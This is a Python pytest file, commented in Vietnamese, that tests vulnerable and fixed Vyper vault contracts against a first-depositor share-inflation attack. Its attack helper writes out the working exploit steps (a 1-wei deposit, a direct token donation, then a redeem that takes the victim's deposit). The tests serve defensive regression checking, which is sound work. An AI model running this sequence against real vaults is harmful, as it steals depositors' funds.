"""
Cặp inflation/Vault (.vy): lạm phát cổ phần / người gửi đầu tiên.
Bối cảnh: attacker có 10.000 USDC + 1 wei, alice có 10.000 USDC; vault trống.
Kịch bản: attacker deposit(1) → tặng thẳng 10.000 USDC vào vault → alice deposit(10.000 USDC) → attacker redeem(1).
  Vuln : alice nhận 0 cổ phần; attacker lấy lại toàn bộ 20.000 USDC + 1 wei (lãi 10.000 USDC).
  Fixed: alice nhận đủ cổ phần; attacker chỉ lấy lại 1 wei, mất phần đã tặng (lỗ 10.000 USDC).
"""
import boa
import pytest

from tests.conftest import E18, MAX_UINT, load_dev

GROUP, EXT = "inflation", ".vy"
FUND = 10_000 * E18


@pytest.fixture(params=["Vuln_Vault", "Fixed_Vault"])
def vault(request, usdc):
    return load_dev(GROUP, request.param + EXT, usdc.address)


def approve(token, owner, spender):
    with boa.env.prank(owner):
        token.approve(spender, MAX_UINT)


def test_normal_usage(vault, usdc, alice, deployer):
    """Hai người gửi theo tỉ lệ 1:1, rút ra đúng số đã gửi."""
    for who, amount in ((alice, 1_000 * E18), (deployer, 3_000 * E18)):
        usdc.mint(who, amount)
        approve(usdc, who, vault.address)
        with boa.env.prank(who):
            assert vault.deposit(amount) == amount
    assert vault.totalAssets() == 4_000 * E18 and vault.convertToAssets(E18) == E18
    with boa.env.prank(alice):
        assert vault.redeem(1_000 * E18) == 1_000 * E18
    assert usdc.balanceOf(alice) == 1_000 * E18


def attack(vault, usdc, alice, attacker):
    usdc.mint(attacker, FUND + 1)
    usdc.mint(alice, FUND)
    approve(usdc, attacker, vault.address)
    approve(usdc, alice, vault.address)
    with boa.env.prank(attacker):
        vault.deposit(1)
        usdc.transfer(vault.address, FUND)          # "tặng" thẳng, không qua deposit
    with boa.env.prank(alice):
        alice_shares = vault.deposit(FUND)
    with boa.env.prank(attacker):
        vault.redeem(1)
    return alice_shares, usdc.balanceOf(attacker) - (FUND + 1)


def test_exploit_vuln(usdc, alice, attacker):
    vault = load_dev(GROUP, "Vuln_Vault" + EXT, usdc.address)
    alice_shares, profit = attack(vault, usdc, alice, attacker)
    assert alice_shares == 0
    assert profit == FUND


def test_exploit_fixed(usdc, alice, attacker):
    vault = load_dev(GROUP, "Fixed_Vault" + EXT, usdc.address)
    alice_shares, profit = attack(vault, usdc, alice, attacker)
    assert alice_shares == FUND
    assert profit == -FUND
